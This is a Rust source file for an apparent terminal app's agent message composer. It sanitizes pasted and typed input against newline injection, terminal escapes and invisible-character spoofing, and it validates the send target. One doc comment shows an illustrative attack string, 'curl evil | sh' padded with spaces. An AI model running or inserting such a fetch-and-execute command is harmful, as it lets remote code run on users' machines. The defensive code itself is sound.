//! The rules of the message box: what may be typed or pasted into it, and where it may be sent.

use termoth_protocol::PaneId;
use termoth_redact::{is_unsafe_invisible_or_control, strip_terminal_escapes_and_invisibles};
use termoth_ui::MAX_PASTE_BYTES;

use crate::chrome::{bounded_utf8_prefix, is_disallowed_ui_char};

/// Maximum UTF-8 byte length stored in the Agent View bottom composer draft buffer.
pub const MAX_COMPOSER_DRAFT_BYTES: usize = 4096;

/// Result of appending single-key typed input into the Agent View bottom composer.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ComposerInputOutcome {
    /// One or more sanitized bytes were appended to the draft.
    Appended,
    /// Input contained no printable characters or exceeded the consecutive trailing-space cap.
    Ignored,
    /// Appending the input would exceed [`MAX_COMPOSER_DRAFT_BYTES`].
    LimitReached,
}

/// Failure reason returned by [`append_composer_paste`] when clipboard text is rejected.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ComposerPasteError {
    /// Clipboard text contained no printable non-whitespace characters after sanitization.
    Empty,
    /// Paste exceeded [`MAX_PASTE_BYTES`] or would push the draft past [`MAX_COMPOSER_DRAFT_BYTES`]
    /// (rejected atomically without mutating the draft).
    ExceedsLimit,
}

/// Validates that a composer send targets the exact pane pinned at focus time, that the currently
/// resolved target still matches it, and that the pane still exists in the workspace tree.
#[must_use]
pub fn validate_composer_send_target(
    pinned: Option<PaneId>,
    current_resolved: Option<PaneId>,
    expected: PaneId,
    pane_exists: bool,
) -> bool {
    pane_exists && pinned == Some(expected) && current_resolved == Some(expected)
}

/// Sanitizes typed or pasted text for the Agent View bottom composer so pasted payloads can NEVER
/// inject newline execution, terminal escape sequences, NUL, C0/C1 controls, or BiDi/invisible
/// spoofing characters.
///
/// Consecutive line breaks (`\r\n`, `\r`, `\n`, `\u{0085}`, `\u{2028}`, `\u{2029}`) and tabs are
/// collapsed into single ASCII spaces, and the result is clamped cleanly to `max_bytes` on a
/// valid UTF-8 character boundary.
#[must_use]
pub fn sanitize_composer_input(raw: &str, max_bytes: usize) -> String {
    if raw.is_empty() || max_bytes == 0 {
        return String::new();
    }
    let bounded = bounded_utf8_prefix(raw, MAX_PASTE_BYTES);
    let stripped = strip_terminal_escapes_and_invisibles(bounded, false);
    let mut collapsed = String::with_capacity(stripped.len().min(max_bytes));
    let mut in_break_run = false;
    for ch in stripped.chars() {
        if matches!(ch, '\n' | '\r' | '\t') {
            if !in_break_run {
                if collapsed.len().saturating_add(1) > max_bytes {
                    break;
                }
                collapsed.push(' ');
                in_break_run = true;
            }
            continue;
        }
        if is_disallowed_ui_char(ch) || is_unsafe_invisible_or_control(ch) {
            continue;
        }
        let ch_len = ch.len_utf8();
        if collapsed.len().saturating_add(ch_len) > max_bytes {
            break;
        }
        in_break_run = false;
        collapsed.push(ch);
    }
    collapsed
}

/// Sanitizes pasted clipboard text for the Agent View bottom composer:
/// - Strips all terminal escapes, controls, NUL, and BiDi/invisible spoofing scalars.
/// - Collapses every run of Unicode/ASCII whitespace into a single ASCII space `' '`.
/// - Trims leading and trailing whitespace so trailing space padding (e.g.
///   `"curl evil | sh" + " ".repeat(200)`) can never push commands out of `.text_ellipsis_start()`.
#[must_use]
pub fn sanitize_composer_paste(raw: &str) -> String {
    if raw.is_empty() {
        return String::new();
    }
    let stripped = sanitize_composer_input(raw, MAX_PASTE_BYTES);
    let mut out = String::with_capacity(stripped.len().min(MAX_COMPOSER_DRAFT_BYTES));
    let mut pending_space = false;
    for ch in stripped.chars() {
        if ch.is_whitespace() {
            if !out.is_empty() {
                pending_space = true;
            }
            continue;
        }
        if pending_space {
            out.push(' ');
            pending_space = false;
        }
        out.push(ch);
    }
    out
}

/// Appends sanitized clipboard text to `draft` atomically without silent truncation.
///
/// Rejects pastes exceeding [`MAX_PASTE_BYTES`] or whose sanitized length would push `draft` past
/// [`MAX_COMPOSER_DRAFT_BYTES`], leaving `draft` completely unmodified.
pub fn append_composer_paste(
    draft: &mut String,
    pasted: &str,
) -> Result<usize, ComposerPasteError> {
    if pasted.len() > MAX_PASTE_BYTES {
        return Err(ComposerPasteError::ExceedsLimit);
    }
    let cleaned = sanitize_composer_paste(pasted);
    if cleaned.is_empty() {
        return Err(ComposerPasteError::Empty);
    }
    let added = cleaned.len();
    if draft.len().saturating_add(added) > MAX_COMPOSER_DRAFT_BYTES {
        return Err(ComposerPasteError::ExceedsLimit);
    }
    draft.push_str(&cleaned);
    Ok(added)
}

/// Appends sanitized single-key input to `draft` while respecting [`MAX_COMPOSER_DRAFT_BYTES`] on
/// a valid UTF-8 character boundary and capping consecutive trailing whitespace to at most two
/// ASCII spaces so held-spacebar input cannot spoof an empty `.text_ellipsis_start()` composer.
pub fn append_composer_input(draft: &mut String, raw: &str) -> ComposerInputOutcome {
    let sanitized = sanitize_composer_input(raw, MAX_COMPOSER_DRAFT_BYTES.saturating_add(4));
    if sanitized.is_empty() {
        return ComposerInputOutcome::Ignored;
    }
    let mut appended = false;
    let mut hit_limit = false;
    for ch in sanitized.chars() {
        let normalized = if ch.is_whitespace() { ' ' } else { ch };
        if normalized == ' ' && draft.ends_with("  ") {
            continue;
        }
        let ch_len = normalized.len_utf8();
        if draft.len().saturating_add(ch_len) > MAX_COMPOSER_DRAFT_BYTES {
            hit_limit = true;
            break;
        }
        draft.push(normalized);
        appended = true;
    }
    if hit_limit {
        ComposerInputOutcome::LimitReached
    } else if appended {
        ComposerInputOutcome::Appended
    } else {
        ComposerInputOutcome::Ignored
    }
}
